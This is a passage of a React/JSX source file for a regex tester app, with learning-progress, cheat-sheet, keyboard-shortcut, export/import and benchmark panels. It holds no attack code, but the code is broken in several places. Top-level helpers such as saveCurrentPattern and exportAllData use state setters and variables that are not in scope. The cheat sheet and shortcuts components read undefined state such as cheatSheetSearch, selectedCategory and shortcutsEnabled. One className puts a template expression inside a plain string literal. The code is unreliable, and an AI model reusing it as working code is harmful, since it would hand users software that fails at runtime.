              <div className="time-series">
                <h5>Performance Over Time</h5>
                <div className="time-series-chart">
                  {performanceTrends.timeSeries.map((point, index) => (
                    <div key={index} className="time-point">
                      <div 
                        className="time-bar"
                        style={{ height: `${Math.min(100, (point.executionTime / 100) * 100)}%` }}
                        title={`${point.date}: ${formatTime(point.executionTime)}`}
                      ></div>
                      <div className="time-label">{point.date.split('-').pop()}</div>
                    </div>
                  ))}
                </div>
              </div>
            )}
          </div>
        )}

        {activeView === 'categories' && (
          <div className="categories-view">
            <h4>Pattern Categories</h4>
            <div className="categories-grid">
              {Object.entries(analytics.patternCategories)
                .filter(([_, data]) => data.count > 0)
                .sort(([_, a], [__, b]) => b.count - a.count)
                .map(([category, data]) => (
                  <div 
                    key={category} 
                    className="category-card"
                    style={{ borderLeftColor: getCategoryColor(category) }}
                  >
                    <div className="category-header">
                      <span className="category-name">
                        {category.charAt(0).toUpperCase() + category.slice(1)}
                      </span>
                      <span className="category-count">{data.count}</span>
                    </div>
                    <div className="category-patterns">
                      {data.patterns.slice(0, 3).map((pattern, index) => (
                        <code key={index} className="category-pattern">
                          {pattern.length > 30 ? pattern.substring(0, 30) + '...' : pattern}
                        </code>
                      ))}
                      {data.patterns.length > 3 && (
                        <div className="more-patterns">
                          +{data.patterns.length - 3} more patterns
                        </div>
                      )}
                    </div>
                  </div>
                ))}
            </div>
          </div>
        )}
      </div>
    </div>
  );
};

// Learning Progress Display Component
const LearningProgressTracker = ({ 
  progress, 
  onShowLearningPanel, 
  onStartChallenge,
  onResetProgress 
}) => {
  const [activeTab, setActiveTab] = useState('overview');
  const stats = getProgressStats(progress);
  const recommendations = getRecommendedChallenges(progress);

  const getLevelColor = (level) => {
    switch (level) {
      case 'Beginner': return '#ff6b6b';
      case 'Beginner+': return '#ff9e6b';
      case 'Intermediate': return '#4ecdc4';
      case 'Advanced': return '#45b7d1';
      case 'Expert': return '#5f27cd';
      default: return '#8395a7';
    }
  };

  const getSkillIcon = (category) => {
    const icons = {
      basicSyntax: '🔤',
      quantifiers: '♾️',
      characterClasses: '🔠',
      groups: '👥',
      lookarounds: '👀',
      anchors: '⚓',
      flags: '🚩'
    };
    return icons[category] || '📚';
  };

  const formatCategoryName = (category) => {
    return category.replace(/([A-Z])/g, ' $1').replace(/^./, str => str.toUpperCase());
  };

  return (
    <div className="learning-section">
      <div className="learning-header">
        <h3>🎯 Learning Progress Tracker</h3>
        <div className="learning-controls">
          <button onClick={onShowLearningPanel} className="control-btn primary">
            📚 Learning Hub
          </button>
          <button onClick={onResetProgress} className="control-btn danger">
            🔄 Reset Progress
          </button>
        </div>
      </div>

      {/* Quick Stats */}
      <div className="learning-quick-stats">
        <div className="level-badge" style={{ backgroundColor: getLevelColor(progress.userLevel) }}>
          <div className="level-name">{progress.userLevel}</div>
          <div className="level-points">{progress.totalPoints} XP</div>
        </div>
        
        <div className="quick-stat">
          <div className="stat-value">{progress.completedChallenges}</div>
          <div className="stat-label">Challenges</div>
        </div>
        
        <div className="quick-stat">
          <div className="stat-value">{progress.streak}</div>
          <div className="stat-label">Day Streak</div>
        </div>
        
        <div className="quick-stat">
          <div className="stat-value">{progress.achievements.length}</div>
          <div className="stat-label">Achievements</div>
        </div>
      </div>

      {/* Learning Navigation */}
      <div className="learning-nav">
        <button 
          className={`learning-nav-btn ${activeTab === 'overview' ? 'active' : ''}`}
          onClick={() => setActiveTab('overview')}
        >
          📊 Overview
        </button>
        <button 
          className={`learning-nav-btn ${activeTab === 'skills' ? 'active' : ''}`}
          onClick={() => setActiveTab('skills')}
        >
          🎯 Skills
        </button>
        <button 
          className={`learning-nav-btn ${activeTab === 'achievements' ? 'active' : ''}`}
          onClick={() => setActiveTab('achievements')}
        >
          🏆 Achievements
        </button>
        <button 
          className={`learning-nav-btn ${activeTab === 'recommendations' ? 'active' : ''}`}
          onClick={() => setActiveTab('recommendations')}
        >
          💡 Recommendations
        </button>
      </div>

      {/* Learning Content */}
      <div className="learning-content">
        {activeTab === 'overview' && (
          <div className="overview-tab">
            <div className="progress-overview">
              <div className="completion-card">
                <h4>Overall Progress</h4>
                <div className="completion-circle">
                  <div 
                    className="circle-progress"
                    style={{ 
                      background: `conic-gradient(#4ecdc4 ${stats.completionRate}%, #e0e0e0 0)` 
                    }}
                  >
                    <div className="circle-inner">
                      <span className="completion-percent">{Math.round(stats.completionRate)}%</span>
                      <span className="completion-text">Complete</span>
                    </div>
                  </div>
                </div>
                <div className="completion-stats">
                  <span>{stats.completedChallenges} / {stats.totalChallenges} challenges</span>
                </div>
              </div>

              <div className="next-level-card">
                <h4>Next Level: {stats.nextLevel?.name || 'Max Level'}</h4>
                {stats.nextLevel && (
                  <>
                    <div className="level-progress">
                      <div className="progress-bar">
                        <div 
                          className="progress-fill"
                          style={{ 
                            width: `${(progress.totalPoints / stats.nextLevel.points) * 100}%` 
                          }}
                        ></div>
                      </div>
                      <div className="level-points">
                        {progress.totalPoints} / {stats.nextLevel.points} XP
                      </div>
                    </div>
                    <div className="level-requirements">
                      {stats.nextLevel.points - progress.totalPoints} XP needed
                    </div>
                  </>
                )}
              </div>
            </div>

            <div className="recent-activity">
              <h4>Recent Activity</h4>
              <div className="activity-list">
                {progress.practiceHistory?.slice(0, 5).map((activity, index) => (
                  <div key={activity.id} className="activity-item">
                    <span className="activity-icon">
                      {activity.success ? '✅' : '❌'}
                    </span>
                    <span className="activity-details">
                      Practiced {formatCategoryName(activity.category)}
                    </span>
                    <span className="activity-time">
                      {new Date(activity.timestamp).toLocaleDateString()}
                    </span>
                  </div>
                ))}
                {(!progress.practiceHistory || progress.practiceHistory.length === 0) && (
                  <div className="no-activity">No recent activity</div>
                )}
              </div>
            </div>
          </div>
        )}

        {activeTab === 'skills' && (
          <div className="skills-tab">
            <h4>Skill Matrix</h4>
            <div className="skills-grid">
              {stats.skillProgress.map((skill) => (
                <div key={skill.category} className="skill-card">
                  <div className="skill-header">
                    <span className="skill-icon">{getSkillIcon(skill.category)}</span>
                    <span className="skill-name">{formatCategoryName(skill.category)}</span>
                    <span className="skill-level">Lvl {skill.level}</span>
                  </div>
                  
                  <div className="skill-progress">
                    <div className="progress-bar">
                      <div 
                        className="progress-fill"
                        style={{ width: `${skill.progress}%` }}
                      ></div>
                    </div>
                    <div className="progress-text">{Math.round(skill.progress)}%</div>
                  </div>
                  
                  <div className="skill-stats">
                    <span>{progress.skillMatrix[skill.category].completed.length} completed</span>
                    {skill.nextLevelPoints > 0 && (
                      <span>{skill.nextLevelPoints} XP to next level</span>
                    )}
                  </div>
                </div>
              ))}
            </div>
          </div>
        )}

        {activeTab === 'achievements' && (
          <div className="achievements-tab">
            <h4>Achievements</h4>
            <div className="achievements-grid">
              {progress.achievements.map((achievement) => (
                <div key={achievement.id} className="achievement-card unlocked">
                  <div className="achievement-icon">{achievement.icon}</div>
                  <div className="achievement-content">
                    <div className="achievement-title">{achievement.title}</div>
                    <div className="achievement-description">{achievement.description}</div>
                    <div className="achievement-points">+{achievement.points} XP</div>
                    {achievement.unlockedAt && (
                      <div className="achievement-date">
                        Unlocked {new Date(achievement.unlockedAt).toLocaleDateString()}
                      </div>
                    )}
                  </div>
                </div>
              ))}
              
              {/* Show locked achievements */}
              {achievements
                .filter(a => !progress.achievements.some(ua => ua.id === a.id))
                .map((achievement) => (
                  <div key={achievement.id} className="achievement-card locked">
                    <div className="achievement-icon">🔒</div>
                    <div className="achievement-content">
                      <div className="achievement-title">???</div>
                      <div className="achievement-description">Complete challenges to unlock</div>
                    </div>
                  </div>
                ))}
            </div>
          </div>
        )}

        {activeTab === 'recommendations' && (
          <div className="recommendations-tab">
            <h4>Recommended Challenges</h4>
            <div className="recommendations-list">
              {recommendations.length === 0 ? (
                <div className="no-recommendations">
                  <p>🎉 Great job! You've completed all recommended challenges.</p>
                  <p>Keep practicing to unlock more advanced challenges!</p>
                </div>
              ) : (
                recommendations.map((challenge) => (
                  <div key={challenge.id} className="challenge-card">
                    <div className="challenge-header">
                      <span className="challenge-difficulty {challenge.difficulty}">
                        {challenge.difficulty}
                      </span>
                      <span className="challenge-points">+{challenge.points} XP</span>
                    </div>
                    <div className="challenge-title">{challenge.title}</div>
                    <div className="challenge-description">{challenge.description}</div>
                    <div className="challenge-pattern">
                      <code>{challenge.pattern}</code>
                    </div>
                    <button 
                      onClick={() => onStartChallenge(challenge)}
                      className="start-challenge-btn"
                    >
                      Start Challenge
                    </button>
                  </div>
                ))
              )}
            </div>
            
            <div className="practice-tips">
              <h5>💡 Practice Tips</h5>
              <ul>
                <li>Practice daily to maintain your streak</li>
                <li>Focus on your weakest skills for faster improvement</li>
                <li>Try to understand why patterns work, not just how</li>
                <li>Experiment with different test cases</li>
              </ul>
            </div>
          </div>
        )}
      </div>
    </div>
  );
};

// Learning Hub Panel Component
const LearningHubPanel = ({ 
  isOpen, 
  onClose, 
  challenges, 
  onStartChallenge,
  progress 
}) => {
  const [selectedCategory, setSelectedCategory] = useState('basicSyntax');

  if (!isOpen) return null;

  const categoryChallenges = challenges[selectedCategory] || [];

  const getCategoryIcon = (category) => {
    const icons = {
      basicSyntax: '🔤',
      quantifiers: '♾️',
      characterClasses: '🔠',
      groups: '👥',
      lookarounds: '👀',
      anchors: '⚓',
      flags: '🚩'
    };
    return icons[category] || '📚';
  };

  const formatCategoryName = (category) => {
    return category.replace(/([A-Z])/g, ' $1').replace(/^./, str => str.toUpperCase());
  };

  return (
    <div className="learning-hub-overlay">
      <div className="learning-hub-panel">
        <div className="learning-hub-header">
          <h2>📚 Regex Learning Hub</h2>
          <button onClick={onClose} className="close-btn">×</button>
        </div>
        
        <div className="learning-hub-content">
          <div className="categories-sidebar">
            {Object.keys(challenges).map((category) => (
              <button
                key={category}
                className={`category-btn ${selectedCategory === category ? 'active' : ''}`}
                onClick={() => setSelectedCategory(category)}
              >
                <span className="category-icon">{getCategoryIcon(category)}</span>
                <span className="category-name">{formatCategoryName(category)}</span>
                <span className="category-progress">
                  {progress.skillMatrix[category].completed.length} / {challenges[category].length}
                </span>
              </button>
            ))}
          </div>
          
          <div className="challenges-main">
            <h3>{formatCategoryName(selectedCategory)} Challenges</h3>
            <div className="challenges-list">
              {categoryChallenges.map((challenge) => {
                const isCompleted = progress.skillMatrix[selectedCategory].completed.includes(challenge.id);
                
                return (
                  <div key={challenge.id} className={`challenge-item ${isCompleted ? 'completed' : ''}`}>
                    <div className="challenge-status">
                      {isCompleted ? '✅' : '◯'}
                    </div>
                    <div className="challenge-content">
                      <div className="challenge-title">{challenge.title}</div>
                      <div className="challenge-description">{challenge.description}</div>
                      <div className="challenge-pattern">
                        <code>{challenge.pattern}</code>
                      </div>
                      <div className="challenge-points">+{challenge.points} XP</div>
                    </div>
                    <button
                      onClick={() => onStartChallenge(challenge)}
                      className={`start-btn ${isCompleted ? 'completed' : ''}`}
                      disabled={isCompleted}
                    >
                      {isCompleted ? 'Completed' : 'Start'}
                    </button>
                  </div>
                );
              })}
            </div>
          </div>
        </div>
      </div>
    </div>
  );
};

const saveCurrentPattern = () => {
  if (!pattern) {
    setError('No pattern to save');
    return;
  }
  
  const savedPatterns = JSON.parse(localStorage.getItem('regex-saved-patterns') || '[]');
  const existingIndex = savedPatterns.findIndex(p => p.pattern === pattern);
  
  if (existingIndex >= 0) {
    // Update existing pattern
    savedPatterns[existingIndex] = {
      pattern,
      testText,
      flags,
      timestamp: new Date().toISOString(),
      name: `Pattern ${savedPatterns[existingIndex].name || new Date().toLocaleString()}`
    };
    setError('✅ Pattern updated');
  } else {
    // Save new pattern
    savedPatterns.push({
      pattern,
      testText,
      flags,
      timestamp: new Date().toISOString(),
      name: `Pattern ${new Date().toLocaleString()}`
    });
    setError('✅ Pattern saved');
  }
  
  localStorage.setItem('regex-saved-patterns', JSON.stringify(savedPatterns));
  setTimeout(() => setError(''), 3000);
};

const savePatternAs = () => {
  if (!pattern) {
    setError('No pattern to save');
    return;
  }
  
  const name = prompt('Enter a name for this pattern:', `Pattern ${new Date().toLocaleString()}`);
  if (name) {
    const savedPatterns = JSON.parse(localStorage.getItem('regex-saved-patterns') || '[]');
    savedPatterns.push({
      pattern,
      testText,
      flags,
      timestamp: new Date().toISOString(),
      name
    });
    
    localStorage.setItem('regex-saved-patterns', JSON.stringify(savedPatterns));
    setError(`✅ Pattern saved as "${name}"`);
    setTimeout(() => setError(''), 3000);
  }
};

const loadPatternDialog = () => {
  const savedPatterns = JSON.parse(localStorage.getItem('regex-saved-patterns') || '[]');
  if (savedPatterns.length === 0) {
    setError('No saved patterns found');
    return;
  }
  
  const patternNames = savedPatterns.map((p, i) => `${i + 1}. ${p.name}`).join('\n');
  const choice = prompt(`Saved patterns:\n${patternNames}\n\nEnter pattern number to load:`);
  const index = parseInt(choice) - 1;
  
  if (index >= 0 && index < savedPatterns.length) {
    const selectedPattern = savedPatterns[index];
    setPattern(selectedPattern.pattern);
    setTestText(selectedPattern.testText || '');
    setFlags(selectedPattern.flags || flags);
    setError(`✅ Loaded: ${selectedPattern.name}`);
    setTimeout(() => setError(''), 3000);
  }
};

const duplicatePattern = () => {
  if (!pattern) {
    setError('No pattern to duplicate');
    return;
  }
  
  setPattern(pattern + '');
  setError('✅ Pattern duplicated');
  setTimeout(() => setError(''), 2000);
};

const scrollToPresets = () => {
  const presetsSection = document.querySelector('.presets-section');
  if (presetsSection) {
    presetsSection.scrollIntoView({ behavior: 'smooth', block: 'center' });
    // Highlight the section temporarily
    presetsSection.style.boxShadow = '0 0 0 2px var(--accent-color)';
    setTimeout(() => {
      presetsSection.style.boxShadow = '';
    }, 2000);
  }
};

const showQuickPresetSelector = () => {
  const presetOptions = commonPatterns.map((p, i) => `${i + 1}. ${p.name}`).join('\n');
  const choice = prompt(`Quick preset selector:\n${presetOptions}\n\nEnter preset number:`);
  const index = parseInt(choice) - 1;
  
  if (index >= 0 && index < commonPatterns.length) {
    selectPresetPattern(commonPatterns[index]);
    setError(`✅ Loaded preset: ${commonPatterns[index].name}`);
    setTimeout(() => setError(''), 2000);
  }
};

const exportPattern = () => {
  if (!pattern) {
    setError('No pattern to export');
    return;
  }
  
  const data = {
    pattern,
    testText,
    flags,
    timestamp: new Date().toISOString(),
    version: '1.0'
  };
  
  const blob = new Blob([JSON.stringify(data, null, 2)], { type: 'application/json' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = `regex-pattern-${new Date().toISOString().split('T')[0]}.json`;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  URL.revokeObjectURL(url);
  
  setError('✅ Pattern exported');
  setTimeout(() => setError(''), 2000);
};

const exportAllData = () => {
  const data = {
    pattern,
    testText,
    flags,
    testCases,
    usageAnalytics,
    learningProgress,
    timestamp: new Date().toISOString(),
    version: '1.0'
  };
  
  const blob = new Blob([JSON.stringify(data, null, 2)], { type: 'application/json' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = `regex-workspace-${new Date().toISOString().split('T')[0]}.json`;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  URL.revokeObjectURL(url);
  
  setError('✅ All data exported');
  setTimeout(() => setError(''), 2000);
};

const importPatternDialog = () => {
  const input = document.createElement('input');
  input.type = 'file';
  input.accept = '.json';
  input.onchange = (e) => {
    const file = e.target.files[0];
    if (file) {
      const reader = new FileReader();
      reader.onload = (event) => {
        try {
          const data = JSON.parse(event.target.result);
          if (data.pattern) {
            setPattern(data.pattern);
            setTestText(data.testText || '');
            setFlags(data.flags || flags);
            setError('✅ Pattern imported successfully');
            setTimeout(() => setError(''), 3000);
          } else {
            setError('❌ Invalid pattern file');
          }
        } catch (err) {
          setError('❌ Error reading pattern file');
        }
      };
      reader.readAsText(file);
    }
  };
  input.click();
};

const KeyboardShortcutsHelp = ({ isOpen, onClose, shortcuts, activeShortcuts }) => {
  if (!isOpen) return null;

  // Group shortcuts by category
  const shortcutCategories = {
    'Navigation & UI': [
      '?', 'Escape'
    ],
    'Pattern Operations': [
      'Ctrl+s', 'Ctrl+Shift+s', 'Ctrl+o', 'Ctrl+n', 'Ctrl+d'
    ],
    'Testing & Execution': [
      'F5', 'Ctrl+Enter', 'Ctrl+Shift+Enter', 'F8'
    ],
    'Code Generation': [
      'Ctrl+g', 'Ctrl+Shift+g'
    ],
    'Focus Management': [
      'Ctrl+1', 'Ctrl+2', 'Ctrl+3', 'Ctrl+4'
    ],
    'Flags Toggle': [
      'Alt+g', 'Alt+i', 'Alt+m', 'Alt+s'
    ],
    'Analytics & Learning': [
      'Ctrl+Shift+a', 'Ctrl+Shift+l', 'F1'
    ],
    'Preset Patterns': [
      'Ctrl+p', 'Ctrl+Shift+p'
    ],
    'Clear Operations': [
      'Ctrl+Delete', 'Ctrl+Shift+Delete'
    ],
    'Export/Import': [
      'Ctrl+e', 'Ctrl+Shift+e', 'Ctrl+i'
    ]
  };

  const formatKey = (key) => {
    const keyMap = {
      'Ctrl': 'Ctrl',
      'Shift': 'Shift',
      'Alt': 'Alt',
      'Enter': '↵',
      'Escape': 'Esc',
      'Delete': 'Del',
      ' ': 'Space'
    };
    
    return key.split('+').map(part => {
      const formatted = keyMap[part] || part;
      return `<kbd>${formatted}</kbd>`;
    }).join(' + ');
  };

  return (
    <div className="shortcuts-help-overlay" onClick={onClose}>
      <div className="shortcuts-help-panel" onClick={e => e.stopPropagation()}>
        <div className="shortcuts-help-header">
          <h2>⌨️ Keyboard Shortcuts</h2>
          <button onClick={onClose} className="close-btn">×</button>
        </div>
        
        <div className="shortcuts-help-content">
          <div className="shortcuts-categories">
            {Object.entries(shortcutCategories).map(([category, shortcutKeys]) => (
              <div key={category} className="shortcuts-category">
                <h3>{category}</h3>
                <div className="shortcuts-list">
                  {shortcutKeys.map(shortcutKey => {
                    const shortcut = shortcuts[shortcutKey];
                    const isActive = activeShortcuts.has(shortcutKey);
                    
                    return (
                      <div 
                        key={shortcutKey} 
                        className={`shortcut-item ${isActive ? 'active' : ''}`}
                      >
                        <div 
                          className="shortcut-keys"
                          dangerouslySetInnerHTML={{ __html: formatKey(shortcutKey) }}
                        />
                        <div className="shortcut-description">
                          {shortcut?.description || 'No description'}
                        </div>
                      </div>
                    );
                  })}
                </div>
              </div>
            ))}
          </div>
          
          <div className="shortcuts-footer">
            <div className="shortcuts-tips">
              <h4>💡 Tips</h4>
              <ul>
                <li>Shortcuts work when focused anywhere in the application</li>
                <li>Use <kbd>Esc</kbd> to close any open modal or panel</li>
                <li>Press <kbd>?</kbd> anytime to show/hide this help</li>
                <li>Visual feedback appears when shortcuts are executed</li>
              </ul>
            </div>
            
            <div className="shortcuts-settings">
              <label className="setting-toggle">
                <input
                  type="checkbox"
                  checked={shortcutsEnabled}
                  onChange={(e) => setShortcutsEnabled(e.target.checked)}
                />
                <span className="toggle-slider"></span>
                <span>Enable Keyboard Shortcuts</span>
              </label>
            </div>
          </div>
        </div>
      </div>
    </div>
  );
};

// Shortcut Indicator Component (shows in corner of screen)
const ShortcutIndicator = ({ shortcutsEnabled, activeShortcuts, onShowHelp }) => {
  const [showIndicator, setShowIndicator] = useState(true);

  if (!showIndicator) return null;

  return (
    <div className="shortcut-indicator">
      <button
        onClick={onShowHelp}
        className="indicator-btn"
        title="Keyboard Shortcuts (?)"
      >
        ⌨️
        {activeShortcuts.size > 0 && (
          <span className="active-count">{activeShortcuts.size}</span>
        )}
      </button>
      
      {!shortcutsEnabled && (
        <div className="shortcuts-disabled" title="Shortcuts disabled">
          ⚠️
        </div>
      )}
    </div>
  );
};

// Regex Cheat Sheet Component
const RegexCheatSheet = ({ isOpen, onClose, onUsePattern }) => {
  const [selectedItem, setSelectedItem] = useState(null);

  // Filter items based on search and category
  const filteredItems = regexCheatSheetData.items.filter(item => {
    const matchesSearch = !cheatSheetSearch || 
      item.syntax.toLowerCase().includes(cheatSheetSearch.toLowerCase()) ||
      item.name.toLowerCase().includes(cheatSheetSearch.toLowerCase()) ||
      item.description.toLowerCase().includes(cheatSheetSearch.toLowerCase());
    
    const matchesCategory = selectedCategory === 'all' || item.category === selectedCategory;
    
    return matchesSearch && matchesCategory;
  });

  const handleUsePattern = (pattern) => {
    onUsePattern(pattern);
    onClose();
  };

  if (!isOpen) return null;

  return (
    <div className="cheatsheet-overlay" onClick={onClose}>
      <div className="cheatsheet-panel" onClick={e => e.stopPropagation()}>
        <div className="cheatsheet-header">
          <h2>📖 Regex Cheat Sheet</h2>
          <button onClick={onClose} className="close-btn">×</button>
        </div>

        <div className="cheatsheet-controls">
          <div className="search-box">
            <input
              type="text"
              placeholder="Search syntax, names, or descriptions..."
              value={cheatSheetSearch}
              onChange={(e) => setCheatSheetSearch(e.target.value)}
              className="search-input"
            />
            <span className="search-icon">🔍</span>
          </div>

          <div className="category-filters">
            <button
              className={`category-filter ${selectedCategory === 'all' ? 'active' : ''}`}
              onClick={() => setSelectedCategory('all')}
            >
              📚 All
            </button>
            {Object.entries(regexCheatSheetData.categories).map(([key, category]) => (
              <button
                key={key}
                className={`category-filter ${selectedCategory === key ? 'active' : ''}`}
                onClick={() => setSelectedCategory(key)}
              >
                {category.icon} {category.name}
              </button>
            ))}
          </div>
        </div>

        <div className="cheatsheet-content">
          <div className="cheatsheet-sidebar">
            <div className="items-list">
              {filteredItems.map((item, index) => (
                <button
                  key={index}
                  className={`item-preview ${selectedItem === item ? 'active' : ''}`}
                  onClick={() => setSelectedItem(item)}
                >
                  <div className="item-syntax">{item.syntax}</div>
                  <div className="item-name">{item.name}</div>
                  <div className="item-category">
                    {regexCheatSheetData.categories[item.category].icon}
                  </div>
                </button>
              ))}
            </div>
          </div>

          <div className="cheatsheet-main">
            {selectedItem ? (
              <div className="item-detail">
                <div className="item-header">
                  <div className="item-title">
                    <h3>{selectedItem.name}</h3>
                    <code className="syntax-display">{selectedItem.syntax}</code>
                  </div>
                  <button
                    onClick={() => handleUsePattern(selectedItem.syntax)}
                    className="use-pattern-btn"
                  >
                    Use Pattern
                  </button>
                </div>

                <div className="item-description">
                  <p>{selectedItem.description}</p>
                </div>

                {selectedItem.notes && (
                  <div className="item-notes">
                    <h4>📝 Notes</h4>
                    <p>{selectedItem.notes}</p>
                  </div>
                )}

                {selectedItem.usage && (
                  <div className="item-usage">
                    <h4>🎯 Common Usage</h4>
                    <p>{selectedItem.usage}</p>
                  </div>
                )}

                <div className="item-examples">
                  <h4>🔍 Examples</h4>
                  {selectedItem.examples.map((example, exIndex) => (
                    <div key={exIndex} className="example">
                      <div className="example-header">
                        <code className="example-pattern">{example.pattern}</code>
                        <span className="example-description">{example.description}</span>
                      </div>
                      <div className="example-test">
                        <strong>Test:</strong> <code>{example.test}</code>
                      </div>
                      <div className="example-result">
                        <strong>Matches:</strong> {example.matches.length > 0 ? (
                          example.matches.map((match, i) => (
                            <span key={i} className="match-badge">"{match}"</span>
                          ))
                        ) : (
                          <span className="no-match">No matches</span>
                        )}
                      </div>
                    </div>
                  ))}
                </div>
              </div>
            ) : (
              <div className="no-selection">
                <div className="no-selection-icon">📖</div>
                <h3>Select a regex element</h3>
                <p>Choose from the list to see detailed syntax, examples, and usage information.</p>
                <div className="quick-stats">
                  <div className="stat">
                    <strong>{regexCheatSheetData.items.length}</strong>
                    <span>Regex Elements</span>
                  </div>
                  <div className="stat">
                    <strong>{Object.keys(regexCheatSheetData.categories).length}</strong>
                    <span>Categories</span>
                  </div>
                  <div className="stat">
                    <strong>{regexCheatSheetData.items.reduce((sum, item) => sum + item.examples.length, 0)}</strong>
                    <span>Examples</span>
                  </div>
                </div>
              </div>
            )}
          </div>
        </div>

        <div className="cheatsheet-footer">
          <div className="footer-tips">
            <strong>💡 Tip:</strong> Click "Use Pattern" to apply any syntax directly to your workspace
          </div>
          <div className="footer-actions">
            <button onClick={onClose} className="footer-btn">
              Close
            </button>
          </div>
        </div>
      </div>
    </div>
  );
};

// Quick Cheat Sheet Access Component
const QuickCheatSheetAccess = ({ onShowCheatSheet }) => {
  const [showQuickAccess, setShowQuickAccess] = useState(false);

  const quickItems = regexCheatSheetData.items
    .filter(item => ['^', '$', '.', '*', '+', '?', '\\d', '\\w', '\\s', '( )'].includes(item.syntax))
    .slice(0, 8);

  return (
    <div className="quick-cheatsheet">
      <button
        onClick={() => setShowQuickAccess(!showQuickAccess)}
        className="quick-access-btn"
        title="Quick Regex Reference"
      >
        📖 Quick Ref
      </button>

      {showQuickAccess && (
        <div className="quick-access-panel">
          <div className="quick-access-header">
            <h4>Quick Reference</h4>
            <button 
              onClick={() => onShowCheatSheet()}
              className="view-all-btn"
            >
              View All ▶
            </button>
          </div>
          
          <div className="quick-items-grid">
            {quickItems.map((item, index) => (
              <button
                key={index}
                className="quick-item"
                onClick={() => onShowCheatSheet(item.syntax)}
                title={item.description}
              >
                <code className="quick-syntax">{item.syntax}</code>
                <span className="quick-name">{item.name}</span>
              </button>
            ))}
          </div>

          <div className="quick-categories">
            {Object.entries(regexCheatSheetData.categories).map(([key, category]) => (
              <button
                key={key}
                className="quick-category"
                onClick={() => onShowCheatSheet(key)}
              >
                {category.icon} {category.name}
              </button>
            ))}
          </div>
        </div>
      )}
    </div>
  );
};

// Performance Benchmarking Component
const PerformanceBenchmark = ({ 
  benchmark, 
  onStartBenchmark, 
  onStopBenchmark, 
  onUpdateConfig,
  onClearResults,
  onExportResults 
}) => {
  const [selectedPatterns, setSelectedPatterns] = useState([]);
  const [customPatterns, setCustomPatterns] = useState([]);

  // Sample patterns for quick testing
  const samplePatterns = [
    {
      id: 'email-basic',
      name: 'Email (Basic)',
      pattern: '\\w+@\\w+\\.\\w+',
      flags: 'g',
      category: 'validation'
    },
    {
      id: 'email-strict',
      name: 'Email (Strict)',
      pattern: '^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}$',
      flags: '',
      category: 'validation'
    },
    {
      id: 'phone-us',
      name: 'US Phone',
      pattern: '\\b\\d{3}[-.]?\\d{3}[-.]?\\d{4}\\b',
      flags: 'g',
      category: 'extraction'
    },
    {
      id: 'url-basic',
      name: 'URL (Basic)',
      pattern: 'https?://[^\\s]+',
      flags: 'g',
      category: 'extraction'
    },
    {
      id: 'numbers',
      name: 'Numbers',
      pattern: '\\d+',
      flags: 'g',
      category: 'extraction'
    },
    {
      id: 'words',
      name: 'Words',
      pattern: '\\w+',
      flags: 'g',
      category: 'extraction'
    }
  ];

  const handleAddCustomPattern = () => {
    const newPattern = {
      id: `custom-${Date.now()}`,
      name: `Custom Pattern ${customPatterns.length + 1}`,
      pattern: '',
      flags: 'g',
      category: 'custom'
    };
    setCustomPatterns([...customPatterns, newPattern]);
  };

  const handleUpdateCustomPattern = (id, field, value) => {
    setCustomPatterns(customPatterns.map(pattern => 
      pattern.id === id ? { ...pattern, [field]: value } : pattern
    ));
  };

  const handleRemoveCustomPattern = (id) => {
    setCustomPatterns(customPatterns.filter(pattern => pattern.id !== id));
  };

  const allPatterns = [...samplePatterns, ...customPatterns];
  const selectedPatternData = allPatterns.filter(pattern => 
    selectedPatterns.includes(pattern.id)
  );

  const canStartBenchmark = selectedPatterns.length > 0 && !benchmark.isRunning;

  return (
    <div className="benchmark-section">
      <div className="benchmark-header">
        <h3>⚡ Performance Benchmark</h3>
        <div className="benchmark-controls">
          <button
            onClick={canStartBenchmark ? () => onStartBenchmark(selectedPatternData) : undefined}
            disabled={!canStartBenchmark}
            className={`control-btn ${benchmark.isRunning ? 'secondary' : 'primary'}`}
          >
            {benchmark.isRunning ? '🔄 Running...' : '🚀 Start Benchmark'}
          </button>
          {benchmark.isRunning && (
            <button onClick={onStopBenchmark} className="control-btn danger">
              ⏹️ Stop
            </button>
          )}
          <button onClick={onClearResults} className="control-btn secondary">
            🗑️ Clear Results
          </button>
          {benchmark.results.length > 0 && (
            <button onClick={() => onExportResults(benchmark.results)} className="control-btn secondary">
              📤 Export
            </button>
          )}
        </div>
      </div>

      <div className="benchmark-content">
        {/* Configuration Panel */}
        <div className="benchmark-config">
          <h4>Configuration</h4>
          <div className="config-grid">
            <div className="config-item">
              <label>Iterations per Test</label>
              <input
                type="number"
                value={benchmark.testConfig.iterations}
                onChange={(e) => onUpdateConfig('iterations', parseInt(e.target.value))}
                min="100"
                max="10000"
                step="100"
              />
            </div>
            <div className="config-item">
              <label>Test Text Sizes</label>
              <select
                multiple
                value={benchmark.testConfig.testTextSizes}
                onChange={(e) => {
                  const selected = Array.from(e.target.selectedOptions, option => option.value);
                  onUpdateConfig('testTextSizes', selected);
                }}
                className="multi-select"
              >
                <option value="1KB">1KB</option>
                <option value="10KB">10KB</option>
                <option value="100KB">100KB</option>
                <option value="1MB">1MB</option>
              </select>
            </div>
            <div className="config-item">
              <label>Complexity Levels</label>
              <select
                multiple
                value={benchmark.testConfig.complexityLevels}
                onChange={(e) => {
                  const selected = Array.from(e.target.selectedOptions, option => option.value);
                  onUpdateConfig('complexityLevels', selected);
                }}
                className="multi-select"
              >
                <option value="Simple">Simple</option>
                <option value="Medium">Medium</option>
                <option value="Complex">Complex</option>
              </select>
            </div>
          </div>
        </div>

        {/* Pattern Selection */}
        <div className="pattern-selection">
          <h4>Select Patterns to Benchmark</h4>
          <div className="patterns-grid">
            {allPatterns.map(pattern => (
              <div key={pattern.id} className="pattern-checkbox">
                <label>
                  <input
                    type="checkbox"
                    checked={selectedPatterns.includes(pattern.id)}
                    onChange={(e) => {
                      if (e.target.checked) {
                        setSelectedPatterns([...selectedPatterns, pattern.id]);
                      } else {
                        setSelectedPatterns(selectedPatterns.filter(id => id !== pattern.id));
                      }
                    }}
                  />
                  <span className="pattern-name">{pattern.name}</span>
                  <code className="pattern-preview">{pattern.pattern}</code>
                </label>
              </div>
            ))}
          </div>

          <div className="custom-patterns">
